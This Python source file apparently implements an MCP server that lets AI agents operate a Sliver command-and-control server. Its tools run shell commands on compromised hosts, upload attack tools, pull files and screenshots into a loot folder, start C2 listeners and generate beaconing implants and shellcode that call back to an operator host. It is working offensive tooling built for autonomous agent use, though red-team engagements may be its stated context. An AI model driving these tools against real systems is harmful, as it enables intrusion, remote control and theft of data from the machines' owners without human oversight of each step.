#!/usr/bin/env python3
"""Sliver C2 MCP server for ScopeWeaver (stdio, newline-delimited JSON-RPC).

Bridges a Sliver server's gRPC operator API (multiplayer / operator config) to
MCP tools so ScopeWeaver agents can drive C2 sessions, beacons, listeners and
loot through the standard MCP path (mcp__<server>__<tool>).

Dependencies installed in the image: python3, grpcio, protobuf, sliver-py
(installed with --no-deps; sliver-py's pinned grpcio 1.47 is too old for
Python 3.12).

Configuration:
    --config PATH  or  SLIVER_OPERATOR_CONFIG=/app/loot/sliver/operator.cfg
    (falls back to the newest *.cfg in ~/.sliver-client/configs)

Secrets are never logged: the operator config contains mTLS keys and a token,
it is read from disk and used for the gRPC channel only.
"""

from __future__ import annotations

import argparse
import asyncio
import base64
import glob
import json
import os
import sys
import threading
import time
from typing import Any

# ---------------------------------------------------------------------------
# Arg parsing happens before importing sliver so `--help` works anywhere.
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="Sliver C2 MCP server (stdio)")
    p.add_argument("--config", default=os.environ.get("SLIVER_OPERATOR_CONFIG", ""),
                   help="Sliver operator config file (mTLS cfg)")
    p.add_argument("--loot", default=os.environ.get("SLIVER_LOOT", "/app/loot"),
                   help="Directory where downloads/screenshots/implants are saved")
    p.add_argument("--timeout", type=int, default=int(os.environ.get("SLIVER_MCP_TIMEOUT", "90")),
                   help="Default gRPC / beacon result timeout in seconds")
    p.add_argument("--version", action="store_true", help="Print version and exit")
    return p.parse_args()


VERSION = "0.1.0"


class ToolError(Exception):
    """Error surfaced to the agent as an MCP tool result with isError=true."""


# ---------------------------------------------------------------------------
# Sliver connection
# ---------------------------------------------------------------------------

class SliverSession:
    def __init__(self, config_path: str, loot_dir: str, timeout: int):
        self.config_path = config_path
        self.loot_dir = loot_dir
        self.timeout = timeout
        self._client = None
        self._lock = asyncio.Lock()

    def resolve_config(self) -> str:
        candidates = []
        if self.config_path:
            candidates.append(os.path.expanduser(self.config_path))
        candidates.append(os.path.join(self.loot_dir, "sliver", "operator.cfg"))
        candidates.extend(sorted(glob.glob(os.path.expanduser("~/.sliver-client/configs/*.cfg"))))
        for p in candidates:
            if p and os.path.isfile(p):
                return p
        raise ToolError(
            "Sliver operator config not found. Put a multiplayer cfg at "
            f"{os.path.join(self.loot_dir, 'sliver', 'operator.cfg')} "
            "(generate it on the Sliver server with "
            "`sliver-server operator --name scope --lhost <server-ip> --save operator.cfg`) "
            "or set env SLIVER_OPERATOR_CONFIG to its path."
        )

    async def client(self):
        if self._client is not None and self._client.is_connected():
            return self._client
        async with self._lock:
            if self._client is not None and self._client.is_connected():
                return self._client
            cfg_path = self.resolve_config()
            try:
                from sliver import SliverClient, SliverClientConfig
            except Exception as exc:  # pragma: no cover - import guard
                raise ToolError(f"sliver-py is not importable: {exc}") from exc
            try:
                cfg = SliverClientConfig.parse_config_file(cfg_path)
            except Exception as exc:
                raise ToolError(f"cannot parse Sliver operator config {cfg_path}: {exc}") from exc
            cli = SliverClient(cfg)
            try:
                await cli.connect()
            except Exception as exc:
                raise ToolError(f"cannot connect to Sliver server: {exc}") from exc
            self._client = cli
            return cli

    async def close(self):
        if self._client is not None:
            try:
                await self._client.close()
            except Exception:
                pass
            self._client = None


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _attr(obj: Any, name: str, default: Any = None) -> Any:
    try:
        return getattr(obj, name)
    except Exception:
        return default


def _text(value: Any) -> str:
    if value is None:
        return ""
    if isinstance(value, (bytes, bytearray)):
        return bytes(value).decode("utf-8", "replace")
    return str(value)


def _clip(text: str, limit: int = 60000) -> str:
    if len(text) <= limit:
        return text
    return text[:limit] + f"\n...[truncated, {len(text) - limit} more chars]"


def _json(obj: Any) -> str:
    return json.dumps(obj, ensure_ascii=False, indent=2, default=str)


def _session_info(s: Any) -> dict:
    return {
        "id": _attr(s, "ID", ""),
        "name": _attr(s, "Name", ""),
        "hostname": _attr(s, "Hostname", ""),
        "username": _attr(s, "Username", ""),
        "os": _attr(s, "OS", ""),
        "arch": _attr(s, "Arch", ""),
        "transport": _attr(s, "Transport", ""),
        "remote_address": _attr(s, "RemoteAddress", ""),
        "pid": _attr(s, "PID", 0),
        "filename": _attr(s, "Filename", ""),
        "last_checkin": _attr(s, "LastCheckin", 0),
        "active_c2": _attr(s, "ActiveC2", ""),
        "version": _attr(s, "Version", ""),
        "is_dead": _attr(s, "IsDead", False),
    }


def _beacon_info(b: Any) -> dict:
    return {
        "id": _attr(b, "ID", ""),
        "name": _attr(b, "Name", ""),
        "hostname": _attr(b, "Hostname", ""),
        "username": _attr(b, "Username", ""),
        "os": _attr(b, "OS", ""),
        "arch": _attr(b, "Arch", ""),
        "transport": _attr(b, "Transport", ""),
        "remote_address": _attr(b, "RemoteAddress", ""),
        "pid": _attr(b, "PID", 0),
        "interval": _attr(b, "Interval", 0),
        "jitter": _attr(b, "Jitter", 0),
        "last_checkin": _attr(b, "LastCheckin", 0),
        "next_checkin": _attr(b, "NextCheckin", 0),
        "tasks_count": _attr(b, "TasksCount", 0),
        "tasks_count_completed": _attr(b, "TasksCountCompleted", 0),
        "is_dead": _attr(b, "IsDead", False),
    }


def _job_info(j: Any) -> dict:
    return {
        "id": _attr(j, "ID", 0),
        "name": _attr(j, "Name", ""),
        "description": _attr(j, "Description", ""),
        "protocol": _attr(j, "Protocol", ""),
        "port": _attr(j, "Port", 0),
        "domains": list(_attr(j, "Domains", []) or []),
    }


def _exec_result(resp: Any) -> dict:
    stdout = _text(_attr(resp, "Stdout", b""))
    stderr = _text(_attr(resp, "Stderr", b""))
    out = stdout
    if stderr:
        out += ("\n" if out else "") + "[stderr]\n" + stderr
    result = {"exit_code": _attr(resp, "Status", 0), "output": _clip(out)}
    inner = _attr(resp, "Response", None)
    err = _attr(inner, "Err", "") if inner is not None else ""
    if err:
        result["error"] = err
    return result


def _ensure_loot_path(loot_dir: str, rel: str) -> str:
    """Resolve a path inside the loot directory (uploads only from loot)."""
    root = os.path.realpath(loot_dir)
    target = os.path.realpath(os.path.join(root, rel))
    if target != root and not target.startswith(root + os.sep):
        raise ToolError(f"local_path must stay inside {root}")
    return target


def _shell_for(os_name: str, command: str) -> tuple[str, list[str]]:
    low = (os_name or "").lower()
    if "windows" in low:
        return "cmd.exe", ["/c", command]
    return "/bin/sh", ["-c", command]


async def _interactive(cli, target_kind: str, target_id: str):
    if target_kind == "session":
        obj = await cli.interact_session(target_id)
        if obj is None:
            raise ToolError(f"session {target_id} not found")
        return obj
    if target_kind == "beacon":
        obj = await cli.interact_beacon(target_id)
        if obj is None:
            raise ToolError(f"beacon {target_id} not found")
        return obj
    raise ToolError("target_kind must be 'session' or 'beacon'")


async def _call(interactive, os_name: str, method: str, *args: Any, timeout: int = 90, **kwargs: Any):
    """Call an interactive command on a session (sync) or beacon (task future)."""
    fn = getattr(interactive, method)
    res = await fn(*args, **kwargs)
    # Beacon methods return an asyncio.Future (task result arrives when the
    # beacon checks in); session methods return the protobuf directly.
    if asyncio.isfuture(res):
        try:
            return await asyncio.wait_for(res, timeout=max(1, timeout))
        except asyncio.TimeoutError:
            raise ToolError(
                f"beacon task queued but not completed within {timeout}s "
                "(beacon check-in interval/jitter may be longer; retry the tool later)"
            )
    return res


# ---------------------------------------------------------------------------
# Tool implementations
# ---------------------------------------------------------------------------

async def tool_list_sessions(sl: SliverSession, args: dict) -> str:
    cli = await sl.client()
    sessions = await cli.sessions()
    return _json({"count": len(sessions), "sessions": [_session_info(s) for s in sessions]})


async def tool_list_beacons(sl: SliverSession, args: dict) -> str:
    cli = await sl.client()
    beacons = await cli.beacons()
    return _json({"count": len(beacons), "beacons": [_beacon_info(b) for b in beacons]})


async def tool_list_jobs(sl: SliverSession, args: dict) -> str:
    cli = await sl.client()
    jobs = await cli.jobs()
    return _json({"count": len(jobs), "jobs": [_job_info(j) for j in jobs]})


async def tool_list_implants(sl: SliverSession, args: dict) -> str:
    cli = await sl.client()
    builds = await cli.implant_builds()
    out = []
    for name, cfg in (builds or {}).items():
        out.append({
            "name": name,
            "id": _attr(cfg, "ID", ""),
            "os": _attr(cfg, "GOOS", ""),
            "arch": _attr(cfg, "GOARCH", ""),
            "is_beacon": _attr(cfg, "IsBeacon", False),
            "c2": [{"url": _attr(c, "URL", ""), "priority": _attr(c, "Priority", 0)}
                   for c in (_attr(cfg, "C2", []) or [])],
        })
    return _json({"count": len(out), "implants": out})


async def tool_server_version(sl: SliverSession, args: dict) -> str:
    cli = await sl.client()
    ver = await cli.version()
    return _json({
        "version": _attr(ver, "Version", ""),
        "commit": _attr(ver, "Commit", ""),
        "dirty": _attr(ver, "Dirty", False),
        "compiled_at": _attr(ver, "CompiledAt", ""),
        "os": _attr(ver, "OS", ""),
        "arch": _attr(ver, "Arch", ""),
    })


async def tool_run_command(sl: SliverSession, args: dict) -> str:
    kind = args.get("target_kind", "session")
    tid = args.get("target_id", "")
    command = args.get("command", "")
    if not tid or not command:
        raise ToolError("target_id and command are required")
    timeout = int(args.get("timeout", sl.timeout))
    cli = await sl.client()
    obj = await _interactive(cli, kind, tid)
    exe, argv = _shell_for(_attr(obj, "os", ""), command)
    resp = await _call(obj, _attr(obj, "os", ""), "execute", exe, argv, True, timeout=timeout)
    return _json(_exec_result(resp))


async def tool_list_processes(sl: SliverSession, args: dict) -> str:
    kind = args.get("target_kind", "session")
    tid = args.get("target_id", "")
    timeout = int(args.get("timeout", sl.timeout))
    cli = await sl.client()
    obj = await _interactive(cli, kind, tid)
    resp = await _call(obj, _attr(obj, "os", ""), "ps", timeout=timeout)
    procs = []
    for p in (_attr(resp, "Processes", []) or []):
        procs.append({
            "pid": _attr(p, "Pid", 0),
            "ppid": _attr(p, "Ppid", 0),
            "executable": _attr(p, "Executable", ""),
            "owner": _attr(p, "Owner", ""),
            "architecture": _attr(p, "Architecture", ""),
            "cmdline": list(_attr(p, "CmdLine", []) or []),
        })
    return _json({"count": len(procs), "processes": procs})


async def tool_list_dir(sl: SliverSession, args: dict) -> str:
    kind = args.get("target_kind", "session")
    tid = args.get("target_id", "")
    path = args.get("path", ".")
    timeout = int(args.get("timeout", sl.timeout))
    cli = await sl.client()
    obj = await _interactive(cli, kind, tid)
    resp = await _call(obj, _attr(obj, "os", ""), "ls", path, timeout=timeout)
    files = []
    for f in (_attr(resp, "Files", []) or []):
        files.append({
            "name": _attr(f, "Name", ""),
            "is_dir": _attr(f, "IsDir", False),
            "size": _attr(f, "Size", 0),
            "mod_time": _attr(f, "ModTime", 0),
            "mode": _attr(f, "Mode", ""),
            "link": _attr(f, "Link", ""),
        })
    return _json({"path": _attr(resp, "Path", path), "exists": _attr(resp, "Exists", False), "files": files})


async def tool_upload_file(sl: SliverSession, args: dict) -> str:
    kind = args.get("target_kind", "session")
    tid = args.get("target_id", "")
    local_path = args.get("local_path", "")
    remote_path = args.get("remote_path", "")
    if not local_path or not remote_path:
        raise ToolError("local_path and remote_path are required")
    timeout = int(args.get("timeout", sl.timeout))
    source = _ensure_loot_path(sl.loot_dir, local_path)
    if not os.path.isfile(source):
        raise ToolError(f"local file not found inside loot: {source}")
    with open(source, "rb") as fh:
        data = fh.read()
    cli = await sl.client()
    obj = await _interactive(cli, kind, tid)
    resp = await _call(obj, _attr(obj, "os", ""), "upload", remote_path, data, timeout=timeout)
    return _json({"path": _attr(resp, "Path", remote_path), "bytes": len(data), "ok": True})


async def tool_download_file(sl: SliverSession, args: dict) -> str:
    kind = args.get("target_kind", "session")
    tid = args.get("target_id", "")
    remote_path = args.get("remote_path", "")
    if not remote_path:
        raise ToolError("remote_path is required")
    timeout = int(args.get("timeout", sl.timeout))
    cli = await sl.client()
    obj = await _interactive(cli, kind, tid)
    resp = await _call(obj, _attr(obj, "os", ""), "download", remote_path, False, timeout=timeout)
    data = _attr(resp, "Data", b"") or b""
    if not data:
        raise ToolError(f"download returned no data for {remote_path} (exists={_attr(resp, 'Exists', False)})")
    safe_name = os.path.basename(remote_path.replace("\\", "/")) or "download.bin"
    out_dir = os.path.join(sl.loot_dir, "downloads")
    os.makedirs(out_dir, exist_ok=True)
    stamped = f"{int(time.time())}_{safe_name}"
    dest = os.path.join(out_dir, stamped)
    with open(dest, "wb") as fh:
        fh.write(data)
    result = {"saved_to": dest, "bytes": len(data), "exists": _attr(resp, "Exists", False)}
    if len(data) <= 32768:
        try:
            result["text"] = data.decode("utf-8")
        except UnicodeDecodeError:
            result["base64"] = base64.b64encode(data).decode()
    return _json(result)


async def tool_screenshot(sl: SliverSession, args: dict) -> str:
    kind = args.get("target_kind", "session")
    tid = args.get("target_id", "")
    timeout = int(args.get("timeout", sl.timeout))
    cli = await sl.client()
    obj = await _interactive(cli, kind, tid)
    resp = await _call(obj, _attr(obj, "os", ""), "screenshot", timeout=timeout)
    data = _attr(resp, "Data", b"") or b""
    if not data:
        raise ToolError("screenshot returned no data")
    out_dir = os.path.join(sl.loot_dir, "screenshots")
    os.makedirs(out_dir, exist_ok=True)
    dest = os.path.join(out_dir, f"{int(time.time())}_{tid[:8]}.png")
    with open(dest, "wb") as fh:
        fh.write(data)
    return _json({"saved_to": dest, "bytes": len(data)})


async def tool_start_listener(sl: SliverSession, args: dict) -> str:
    proto = (args.get("protocol") or "mtls").lower()
    lhost = args.get("lhost") or "0.0.0.0"
    lport = int(args.get("lport", 0) or 0)
    persistent = bool(args.get("persistent", False))
    cli = await sl.client()
    if proto == "mtls":
        resp = await cli.start_mtls_listener(host=lhost, port=lport or 8888, persistent=persistent)
    elif proto == "http":
        resp = await cli.start_http_listener(host=lhost, port=lport or 80, website=args.get("website", ""),
                                             domain=args.get("domain", ""), persistent=persistent)
    elif proto == "https":
        resp = await cli.start_https_listener(host=lhost, port=lport or 443, website=args.get("website", ""),
                                             domain=args.get("domain", ""), persistent=persistent)
    elif proto == "dns":
        domains = args.get("domain", "")
        if isinstance(domains, str):
            domains = [d for d in domains.replace(",", " ").split() if d]
        if not domains:
            raise ToolError("domain is required for a dns listener (space/comma separated FQDNs ending with '.')")
        resp = await cli.start_dns_listener(domains=domains, host=lhost, port=lport or 53, persistent=persistent)
    else:
        raise ToolError("protocol must be one of mtls, http, https, dns")
    return _json({"listener": _job_info(resp)})


async def tool_stop_listener(sl: SliverSession, args: dict) -> str:
    job_id = args.get("job_id")
    if job_id is None:
        raise ToolError("job_id is required")
    cli = await sl.client()
    resp = await cli.kill_job(int(job_id))
    return _json({"job_id": int(job_id), "stopped": True, "response": _attr(resp, "ID", int(job_id))})


async def tool_kill_implant(sl: SliverSession, args: dict) -> str:
    kind = args.get("target_kind", "session")
    tid = args.get("target_id", "")
    if not tid:
        raise ToolError("target_id is required")
    cli = await sl.client()
    if kind == "session":
        await cli.kill_session(tid, force=bool(args.get("force", False)))
    elif kind == "beacon":
        await cli.kill_beacon(tid)
    else:
        raise ToolError("target_kind must be 'session' or 'beacon'")
    return _json({"target_kind": kind, "target_id": tid, "killed": True})


async def tool_generate_implant(sl: SliverSession, args: dict) -> str:
    """Best-effort implant generation through the Sliver Generate RPC.

    Note: sliver-py 0.0.19 was generated against Sliver 1.5 protobufs. Core
    session/beacon/file/listener RPCs are stable, but `Generate` gained fields
    in 1.7 (Include*, HTTPC2ConfigName, Exports). If the server rejects the
    request, generate the implant with `sliver-client` on the Sliver server and
    let these MCP tools operate the resulting sessions/beacons.
    """
    name = args.get("name") or f"implant{int(time.time()) % 100000}"
    goos = args.get("os") or "linux"
    goarch = args.get("arch") or "amd64"
    c2_proto = (args.get("protocol") or "mtls").lower()
    lhost = args.get("lhost") or ""
    lport = int(args.get("lport", 0) or 0)
    if not lhost or not lport:
        raise ToolError("lhost and lport are required")
    scheme = {"mtls": "mtls", "http": "http", "https": "https", "dns": "dns"}.get(c2_proto)
    if not scheme:
        raise ToolError("protocol must be one of mtls, http, https, dns")
    fmt_name = (args.get("format") or "executable").upper()
    from sliver.protobuf import client_pb2
    fmt_map = {
        "SHARED_LIB": client_pb2.OutputFormat.SHARED_LIB,
        "SHELLCODE": client_pb2.OutputFormat.SHELLCODE,
        "EXECUTABLE": client_pb2.OutputFormat.EXECUTABLE,
        "SERVICE": client_pb2.OutputFormat.SERVICE,
    }
    if fmt_name not in fmt_map:
        raise ToolError("format must be executable, shared_lib, shellcode or service")
    is_beacon = bool(args.get("beacon", True))
    cfg = client_pb2.ImplantConfig(
        Name=name,
        GOOS=goos,
        GOARCH=goarch,
        IsBeacon=is_beacon,
        BeaconInterval=int(args.get("beacon_interval", 60)),
        BeaconJitter=int(args.get("beacon_jitter", 30)),
        Format=fmt_map[fmt_name],
        IsSharedLib=fmt_name == "SHARED_LIB",
        IsShellcode=fmt_name == "SHELLCODE",
        C2=[client_pb2.ImplantC2(Priority=0, URL=f"{scheme}://{lhost}:{lport}")],
    )
    cli = await sl.client()
    try:
        gen = await cli.generate_implant(cfg)
    except Exception as exc:
        raise ToolError(f"Sliver Generate RPC failed: {exc}") from exc
    f = _attr(gen, "File", None)
    data = _attr(f, "Data", b"") if f is not None else b""
    fname = _attr(f, "Name", name) if f is not None else name
    if not data:
        raise ToolError("Generate returned no file data")
    out_dir = os.path.join(sl.loot_dir, "implants")
    os.makedirs(out_dir, exist_ok=True)
    dest = os.path.join(out_dir, fname)
    with open(dest, "wb") as fh:
        fh.write(data)
    return _json({"saved_to": dest, "bytes": len(data), "implant_name": _attr(gen, "ImplantName", name)})


# ---------------------------------------------------------------------------
# MCP tool catalogue
# ---------------------------------------------------------------------------

TARGET = {
    "target_kind": {"type": "string", "enum": ["session", "beacon"],
                    "description": "Implant kind: session (synchronous) or beacon (async task)"},
    "target_id": {"type": "string", "description": "Session or beacon ID from list_sessions/list_beacons"},
}
TARGET_REQUIRED = ["target_kind", "target_id"]

TOOLS: list[dict] = [
    {
        "name": "list_sessions",
        "description": "List active Sliver sessions (synchronous implants) with id, host, user, OS, transport, last check-in.",
        "inputSchema": {"type": "object", "properties": {}},
        "handler": tool_list_sessions,
    },
    {
        "name": "list_beacons",
        "description": "List active Sliver beacons (asynchronous implants) with id, host, user, OS, interval, jitter, last/next check-in.",
        "inputSchema": {"type": "object", "properties": {}},
        "handler": tool_list_beacons,
    },
    {
        "name": "list_jobs",
        "description": "List running Sliver listeners/jobs (C2 endpoints) with id, protocol and port. Use stop_listener to remove one.",
        "inputSchema": {"type": "object", "properties": {}},
        "handler": tool_list_jobs,
    },
    {
        "name": "list_implants",
        "description": "List previously generated implant builds (name, OS/arch, beacon flag, C2 URLs).",
        "inputSchema": {"type": "object", "properties": {}},
        "handler": tool_list_implants,
    },
    {
        "name": "server_version",
        "description": "Return the connected Sliver server version information.",
        "inputSchema": {"type": "object", "properties": {}},
        "handler": tool_server_version,
    },
    {
        "name": "run_command",
        "description": "Run a shell command on a session or beacon (cmd.exe /c on Windows, /bin/sh -c otherwise) and return exit code + stdout/stderr. For sessions the result is synchronous; for beacons it waits up to timeout seconds for the task result.",
        "inputSchema": {
            "type": "object",
            "properties": {
                **TARGET,
                "command": {"type": "string", "description": "Shell command to execute on the target"},
                "timeout": {"type": "integer", "description": "Seconds to wait for a beacon task result (default 90)"},
            },
            "required": TARGET_REQUIRED + ["command"],
        },
        "handler": tool_run_command,
    },
    {
        "name": "list_processes",
        "description": "List processes on a session or beacon (pid, ppid, executable, owner, cmdline).",
        "inputSchema": {
            "type": "object",
            "properties": {**TARGET, "timeout": {"type": "integer"}},
            "required": TARGET_REQUIRED,
        },
        "handler": tool_list_processes,
    },
    {
        "name": "list_dir",
        "description": "List a remote directory on a session or beacon.",
        "inputSchema": {
            "type": "object",
            "properties": {**TARGET, "path": {"type": "string", "default": "."},
                           "timeout": {"type": "integer"}},
            "required": TARGET_REQUIRED,
        },
        "handler": tool_list_dir,
    },
    {
        "name": "upload_file",
        "description": "Upload a file from the container's loot directory (/app/loot, e.g. tools/, payloads/) to a session or beacon. local_path must stay inside loot.",
        "inputSchema": {
            "type": "object",
            "properties": {
                **TARGET,
                "local_path": {"type": "string", "description": "Path relative to loot dir (e.g. tools/SharpHound.exe)"},
                "remote_path": {"type": "string", "description": "Destination path on the target"},
                "timeout": {"type": "integer"},
            },
            "required": TARGET_REQUIRED + ["local_path", "remote_path"],
        },
        "handler": tool_upload_file,
    },
    {
        "name": "download_file",
        "description": "Download a remote file from a session or beacon into /app/loot/downloads. Returns the saved path and size (and text/base64 if <=32KB).",
        "inputSchema": {
            "type": "object",
            "properties": {**TARGET, "remote_path": {"type": "string"}, "timeout": {"type": "integer"}},
            "required": TARGET_REQUIRED + ["remote_path"],
        },
        "handler": tool_download_file,
    },
    {
        "name": "screenshot",
        "description": "Take a screenshot on a session or beacon and save it under /app/loot/screenshots.",
        "inputSchema": {
            "type": "object",
            "properties": {**TARGET, "timeout": {"type": "integer"}},
            "required": TARGET_REQUIRED,
        },
        "handler": tool_screenshot,
    },
    {
        "name": "start_listener",
        "description": "Start a Sliver C2 listener (mtls/http/https/dns) bound to lhost:lport. Returns the new job.",
        "inputSchema": {
            "type": "object",
            "properties": {
                "protocol": {"type": "string", "enum": ["mtls", "http", "https", "dns"]},
                "lhost": {"type": "string", "description": "Listen address, e.g. 0.0.0.0 or the server IP"},
                "lport": {"type": "integer", "description": "Listen port"},
                "domain": {"type": "string", "description": "HTTPS domain or DNS domains (space/comma separated FQDNs ending with '.')"},
                "website": {"type": "string", "description": "Website content/profile name for http(s)"},
                "persistent": {"type": "boolean", "default": False},
            },
            "required": ["protocol", "lhost", "lport"],
        },
        "handler": tool_start_listener,
    },
    {
        "name": "stop_listener",
        "description": "Stop a Sliver listener/job by numeric job_id.",
        "inputSchema": {
            "type": "object",
            "properties": {"job_id": {"type": "integer"}},
            "required": ["job_id"],
        },
        "handler": tool_stop_listener,
    },
    {
        "name": "kill_implant",
        "description": "Terminate a session (force optional) or kill a beacon by ID.",
        "inputSchema": {
            "type": "object",
            "properties": {**TARGET, "force": {"type": "boolean", "default": False}},
            "required": TARGET_REQUIRED,
        },
        "handler": tool_kill_implant,
    },
    {
        "name": "generate_implant",
        "description": "Best-effort implant generation via Sliver Generate RPC into /app/loot/implants. May be rejected by Sliver >=1.7 (sliver-py 0.0.19 protobufs are from 1.5); if so generate with sliver-client on the Sliver server.",
        "inputSchema": {
            "type": "object",
            "properties": {
                "name": {"type": "string"},
                "os": {"type": "string", "enum": ["linux", "windows", "darwin"], "default": "linux"},
                "arch": {"type": "string", "enum": ["amd64", "386", "arm64"], "default": "amd64"},
                "protocol": {"type": "string", "enum": ["mtls", "http", "https", "dns"], "default": "mtls"},
                "lhost": {"type": "string", "description": "C2 listener host/IP encoded in the implant"},
                "lport": {"type": "integer", "description": "C2 listener port"},
                "format": {"type": "string", "enum": ["executable", "shared_lib", "shellcode", "service"], "default": "executable"},
                "beacon": {"type": "boolean", "default": True},
                "beacon_interval": {"type": "integer", "default": 60},
                "beacon_jitter": {"type": "integer", "default": 30},
            },
            "required": ["lhost", "lport"],
        },
        "handler": tool_generate_implant,
    },
]

TOOL_MAP = {t["name"]: t for t in TOOLS}


# ---------------------------------------------------------------------------
# Minimal MCP stdio JSON-RPC server (newline-delimited JSON, MCP 2024-11-05)
# ---------------------------------------------------------------------------

def _send(obj: dict) -> None:
    sys.stdout.write(json.dumps(obj, ensure_ascii=False) + "\n")
    sys.stdout.flush()


def _result(req_id: Any, result: Any) -> None:
    _send({"jsonrpc": "2.0", "id": req_id, "result": result})


def _error(req_id: Any, code: int, message: str) -> None:
    _send({"jsonrpc": "2.0", "id": req_id, "error": {"code": code, "message": message}})


async def handle_request(req: dict, sl: SliverSession) -> None:
    method = req.get("method", "")
    req_id = req.get("id")
    params = req.get("params") or {}

    if method == "initialize":
        _result(req_id, {
            "protocolVersion": params.get("protocolVersion", "2024-11-05"),
            "capabilities": {"tools": {}},
            "serverInfo": {"name": "sliver", "version": VERSION},
        })
        return
    if method == "notifications/initialized" or method == "notifications/cancelled":
        return
    if method == "ping":
        _result(req_id, {})
        return
    if method == "tools/list":
        _result(req_id, {"tools": [
            {"name": t["name"], "description": t["description"], "inputSchema": t["inputSchema"]}
            for t in TOOLS
        ]})
        return
    if method == "tools/call":
        name = params.get("name", "")
        tool = TOOL_MAP.get(name)
        if not tool:
            _result(req_id, {"content": [{"type": "text", "text": f"unknown tool: {name}"}], "isError": True})
            return
        try:
            text = await tool["handler"](sl, params.get("arguments") or {})
            _result(req_id, {"content": [{"type": "text", "text": text}], "isError": False})
        except ToolError as exc:
            _result(req_id, {"content": [{"type": "text", "text": f"Error: {exc}"}], "isError": True})
        except Exception as exc:  # keep the MCP server alive on unexpected errors
            _result(req_id, {"content": [{"type": "text", "text": f"Error: {type(exc).__name__}: {exc}"}], "isError": True})
        return
    if req_id is not None:
        _error(req_id, -32601, f"Method not found: {method}")


async def run_server(sl: SliverSession) -> None:
    loop = asyncio.get_running_loop()
    queue: asyncio.Queue = asyncio.Queue()

    def reader() -> None:
        for line in sys.stdin:
            line = line.strip()
            if not line:
                continue
            loop.call_soon_threadsafe(queue.put_nowait, line)
        loop.call_soon_threadsafe(queue.put_nowait, None)

    threading.Thread(target=reader, daemon=True).start()
    while True:
        line = await queue.get()
        if line is None:
            break
        try:
            req = json.loads(line)
        except json.JSONDecodeError:
            continue
        if not isinstance(req, dict):
            continue
        try:
            await handle_request(req, sl)
        except Exception as exc:  # never die on one malformed request
            if req.get("id") is not None:
                _error(req.get("id"), -32603, f"internal error: {exc}")
    await sl.close()


def main() -> None:
    args = parse_args()
    if args.version:
        print(f"sliver-mcp {VERSION}")
        return
    sl = SliverSession(args.config, os.path.abspath(args.loot), args.timeout)
    try:
        asyncio.run(run_server(sl))
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
